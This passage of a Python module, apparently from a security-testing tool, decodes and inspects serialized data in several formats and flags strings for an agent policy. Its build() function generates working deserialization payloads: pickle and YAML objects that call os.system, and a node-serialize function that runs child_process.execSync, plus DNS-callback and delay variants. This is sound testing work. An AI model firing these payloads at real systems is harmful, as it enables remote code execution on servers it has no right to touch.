        yield name, base64.b64decode(plain.translate(bytes.maketrans(b"-_", b"+/")) + b"=" * (-len(plain) % 4))


def _broken(fmt: str, d: bytes) -> Optional[SerialError]:
    if fmt == "php":
        try:
            _php_read(d.lstrip(b" \t\r\n"))
        except SerialError as exc:
            return exc
    return None


def unwrap(d: bytes, most: int = MAX_INPUT) -> tuple[Optional[str], list[str], bytes]:
    """(format or None, the wrappings from the outside in, the bytes in them)."""
    second = None
    todo = [([], d)]
    while todo:
        layers, data = todo.pop()
        if fmt := detect(data):
            if not _broken(fmt, data):
                return fmt, layers, data
            second = second or (fmt, layers, data)
        elif len(layers) < MAX_LAYERS:
            todo += reversed([([*layers, name], inner) for name, inner in _peel(data, most)])
    return second or (None, [], d)


def _wrap(d: bytes, layers: list[str]) -> bytes:
    for name in reversed(layers):
        if name in ("gzip", "zlib"):
            d = gzip.compress(d, mtime=0) if name == "gzip" else zlib.compress(d)
        elif name in ("url", "form"):
            d = (quote if name == "url" else quote_plus)(d, safe="").encode("ascii")
        else:
            d = (base64.urlsafe_b64encode if name.startswith("base64url") else base64.b64encode)(d)
            d = d.rstrip(b"=") if name.endswith("-unpadded") else d
    return d


def forms(d: bytes, layers: Optional[list[str]] = None) -> dict:
    """The bytes as they can be put into a request. ``raw`` is None when they are no text; ``wrapped``: in the wrappings they
    came in."""
    try:
        raw: Optional[str] = d.decode("utf-8")
    except UnicodeDecodeError:
        raw = None
    out = {"raw": raw, "base64": base64.b64encode(d).decode(), "base64url": base64.urlsafe_b64encode(d).decode().rstrip("="),
           "url": quote(d, safe="")}
    if layers and (whole := _wrap(d, layers)).isascii():
        out["wrapped"] = whole.decode("ascii")
    return out


def _bytes(text: str) -> bytes:
    data = text.encode("utf-8", "surrogatepass")
    if len(data) > MAX_INPUT:
        raise SerialError(f"larger than {MAX_INPUT} bytes", f"{MAX_INPUT} bayttan büyük")
    return data


def read(text: str, edits: Optional[list[dict]] = None) -> dict:
    """What serialized data in ``text`` holds. With ``edits`` (PHP only) the edited value is what is shown, and ``forms`` has it."""
    fmt, layers, data = unwrap(_bytes(text))
    if fmt is None:
        raise SerialError("no serialized data was recognised (PHP serialize, pickle, Java, .NET, Ruby Marshal, node-serialize, YAML tags)",
                          "serileştirilmiş veri tanınmadı (PHP serialize, pickle, Java, .NET, Ruby Marshal, node-serialize, YAML etiketleri)")
    if edits and fmt != "php":
        raise SerialError(f"only PHP serialize can be edited; this is {FORMATS[fmt]}", f"yalnız PHP serialize düzenlenir; bu {FORMATS[fmt]}")
    out: dict = {"format": fmt, "format_name": FORMATS[fmt], "version": None, "layers": layers, "size": len(data), "classes": [],
                 "rows": [], "rows_left_out": False, "error": None}
    notes: list[str] = []
    rows: Iterator[dict] = iter(())
    if fmt == "php":
        lead = data[:len(data) - len(data.lstrip(b" \t\r\n"))]
        try:
            root, rest = _php_read(data[len(lead):])
        except SerialError as exc:
            if edits:
                raise
            out |= {"error": str(exc), "error_tr": exc.tr}
            out["classes"] = _once(_text(m[1]) for m in re.finditer(rb'[OC]:\+?\d+:"([^"]{1,200})"', data))
        else:
            if edits:
                out["edited"] = [_php_edit(root, e) for e in edits]
                data = lead + _php_write(root) + rest
                root, rest = _php_read(data[len(lead):])        # what is given out was read back
                out |= {"size": len(data), "forms": forms(data, layers)}
            nodes = list(_php_all(root))
            kinds = {n.kind for n in nodes}
            out["classes"] = _once(_text(n.cls or n.data.partition(b":")[0]) for n in nodes if n.cls or n.kind == "enum")
            notes += ["trailing"] * bool(rest.strip()) + ["custom_refs"] * ("custom" in kinds and bool(kinds & {"ref", "sameobject"}))
            rows = _walk(_php_row, _php_kids, root)
    elif fmt == "pickle":
        p = _pickle_read(data if data[:1] == b"\x80" else data.lstrip(b" \t\r\n"))
        out |= {"version": f"protocol {p['protocol']}", "classes": _once(iter(p["names"]))}
        out["calls"] = [{"callable": _clip(name, 200), "args": [_clip(a.text or a.kind, 300) for a in args[:20]]} for name, args in p["calls"]]
        if p["error"]:
            out |= {"error": f"the pickle breaks off: {p['error']}", "error_tr": f"pickle yarıda kesiliyor: {p['error']}"}
        notes += ["calls"] * bool(p["calls"]) + ["trailing"] * (p["end"] is not None and bool(data.lstrip(b" \t\r\n")[p["end"]:].strip()))
        rows = _walk(_py_row, _py_kids, p["root"]) if p["root"] else rows
    elif fmt == "node":
        rows = _walk(_json_row, _json_kids, _json(data))
    elif fmt == "yaml":
        out["classes"] = _yaml_tags(data)
    else:
        names = {"java": _java_names, "ruby": _ruby_names}.get(fmt, _dotnet_names)
        out |= {"classes": _once(names(data)), "version": {"java": "stream version 5", "ruby": "4.8", "dotnet": "1.0", "viewstate": "marker FF 01"}[fmt]}
        notes += ["external"] * (fmt != "ruby") + ["viewstate_mac"] * (fmt == "viewstate")
    room = MAX_SHOWN
    for row in rows:
        room -= sum(map(len, row["path"])) + len(row.get("value") or "")
        if len(out["rows"]) >= MAX_ROWS or room < 0 and out["rows"]:
            out["rows_left_out"] = True
            break
        out["rows"].append(row)
    out["notes"] = [{"code": n, "text": NOTES[n]} for n in notes]
    return out


# -- what a request carries, for the agent policy ----------------------------------------------------------------
_RUN = re.compile(rb"[\x20-\x7e]{6,}")
_VERSION = re.compile(rb"Version=\d+(?:\.\d+){1,3}")
_WORTH = re.compile(rb"(?:[aOCEsS]:\+?\d|[c(\]}]|\x80|\xac\xed|\xff\x01|\x04\x08|\0|\x1f\x8b|\x78|.*!|[\[{].*\$ND_FUNC)|[A-Za-z0-9+/_\-]{12,}[=\s]*\Z|[^%]*%", re.S)


def inner(value, most: int = 1 << 18, limit: int = 5000) -> tuple[list[tuple[str, str]], bool]:
    """([(name, text)] in serialized data, was all of it read?). A text that code may get (an argument, a string without a
    name) is called ``command``. Nothing for a value that is no such data."""
    data = value if isinstance(value, bytes) else value.encode("utf-8", "surrogatepass")
    if len(data) < 6 or not _WORTH.match(data.lstrip(b" \t\r\n")):
        return [], True
    try:
        fmt, layers, data = unwrap(data, most)
    except SerialError:             # unpacks to more than is looked at
        return [], False
    if fmt is None:
        return [], True
    out: list[tuple[str, str]] = []
    if fmt == "php" and not _broken(fmt, data):
        root, rest = _php_read(data.lstrip(b" \t\r\n"))
        for node in _php_all(root):
            out += [(_text(_php_name(k)[0]), _text(v.data) if v.data else v.num.decode("ascii")) for k, v in node.items or () if v.data or v.kind == "int"]
            if node.kind == "custom":
                out.append(("command", _text(node.data)))
        out += [("command", _text(root.data))] if root.data else []
        out += [("command", _text(rest))] if rest.strip() else []
    elif fmt == "pickle":
        p = _pickle_read(data if data[:1] == b"\x80" else data.lstrip(b" \t\r\n"))
        out = p["pairs"] + [("command", s) for s in p["strings"]]
        if len(p["strings"]) > limit or p["error"] == _TOO_MANY:
            return out[:limit], False
    elif fmt == "node":
        todo = [("", _json(data))]
        while todo:
            name, node = todo.pop()
            if isinstance(node, (dict, list)):
                todo += [(str(k), v) for k, v in (node.items() if isinstance(node, dict) else enumerate(node))]
            elif isinstance(node, str):
                out.append(("command" if node.startswith(_NODE_MARK) else name, node))
    elif fmt == "yaml":
        out = [("command", line) for line in _text(data).splitlines()]
    else:
        # A ViewState can hold thousands of labels: only what can be an address, several in one text. A text stands behind its
        # length, which can look like its first letter: so also without that. An assembly's version is no address.
        lines, size = [], 0
        for m in _RUN.finditer(_VERSION.sub(b"", data)):
            if re.search(rb"[.:/]", m[0]):
                run = m[0].decode("ascii")
                if lines and size + 2 * len(run) > 4000:
                    out.append(("command", "\n".join(lines)))
                    lines, size = [], 0
                lines += [run, run[1:]]
                size += 2 * len(run) + 2
        out += [("command", "\n".join(lines))] if lines else []
    return out[:limit + 1], len(out) <= limit


# -- building test data ------------------------------------------------------------------------------------------
PROOFS = ("delay", "callback", "command")
_HOST = re.compile(r"(?=.{1,253}\Z)[A-Za-z0-9](?:[A-Za-z0-9\-]*[A-Za-z0-9])?(?:\.[A-Za-z0-9](?:[A-Za-z0-9\-]*[A-Za-z0-9])?)+")


def callback_host(text: str) -> str:
    """The host of an OAST address, given as a name or as a URL."""
    host = re.sub(r"^[a-z]+://", "", text.strip(), flags=re.I).partition("/")[0].partition(":")[0]
    if not _HOST.fullmatch(host):
        raise SerialError("callback must be an OAST host name such as abc.oast.pro", "geri çağrı bir OAST adresi olmalı, örneğin abc.oast.pro")
    return host


def _pickle_text(module: str, name: str, arg: Any) -> bytes:
    """A protocol 0 pickle (plain ASCII, read by every Python) that calls one function with one argument."""
    if isinstance(arg, int):
        value = b"I%d\n" % arg
    else:           # raw-unicode-escape, as pickle writes it, but without a byte that is no ASCII
        value = b"V" + re.sub(r"[^ -\[\]-~]", lambda m: f"\\u{ord(m[0]):04x}" if ord(m[0]) < 1 << 16 else f"\\U{ord(m[0]):08x}", arg).encode("ascii") + b"\n"
    return b"c%s\n%s\n(%stR." % (module.encode(), name.encode(), value)


def build(fmt: str, *, class_name: str = "", fields: Optional[dict] = None, proof: str = "delay", seconds: int = 5, callback: str = "",
          command: str = "") -> dict:
    """Test data as text. ``php``: an object of ``class_name`` with ``fields``. ``pickle`` / ``yaml`` / ``node``: data that, when
    it is loaded, waits ``seconds``, looks up the name ``callback`` or runs ``command``."""
    if fmt == "php":
        data = _php_write(_php_from({**(fields or {}), "@class": class_name}))
        return {"format": fmt, "forms": forms(data)}
    if fmt not in ("pickle", "yaml", "node"):
        hint = f". {NOTES['external']}" if fmt in FORMATS else ""
        raise SerialError(f"cannot build {_clip(fmt, 40)!r}; use php, pickle, yaml or node{hint}",
                          f"{_clip(fmt, 40)!r} kurulamaz; php, pickle, yaml ya da node kullan" + (
                              ". Bu tür yalnız tanınır: veriyi kendi aracınla üretip gönder" if hint else ""))
    if class_name or fields and fmt != "node":
        raise SerialError("class_name is for php, fields are for php and node", "sınıf adı php, alanlar php ve node içindir")
    if proof not in PROOFS:
        raise SerialError("proof must be delay, callback or command", "kanıt delay, callback ya da command olmalı")
    if proof == "delay" and not 0 <= seconds <= MAX_DELAY_S:
        raise SerialError(f"seconds must be 0 to {MAX_DELAY_S}", f"saniye 0 ile {MAX_DELAY_S} arasında olmalı")
    if proof == "command" and (not command.strip() or len(command) > 4000):
        raise SerialError("command must be 1 to 4000 characters", "komut 1 ile 4000 karakter arasında olmalı")
    host = callback_host(callback) if proof == "callback" else ""
    if fmt == "node":
        quoted = json.dumps(command)
        code = {"delay": f"Atomics.wait(new Int32Array(new SharedArrayBuffer(4)),0,0,{seconds * 1000})",
                "callback": f"require('dns').lookup('{host}',function(){{}})",
                "command": f"try{{return require('child_process').execSync({quoted}).toString()}}catch(e){{return String(e)}}"}[proof]
        # the parentheses at the end are what makes unserialize() run it
        data = json.dumps({**(fields or {}), "x": f"{_NODE_MARK}function(){{{code}}}()"}).encode("ascii")
    else:
        module, name, arg = {"delay": ("time", "sleep", seconds), "callback": ("socket", "gethostbyname", host),
                             "command": ("os", "system", command)}[proof]
        data = _pickle_text(module, name, arg) if fmt == "pickle" else (
            f"!!python/object/apply:{module}.{name} [{json.dumps(arg, ensure_ascii=False)}]".encode("utf-8", "replace"))
    return {"format": fmt, "proof": proof, "forms": forms(data)}
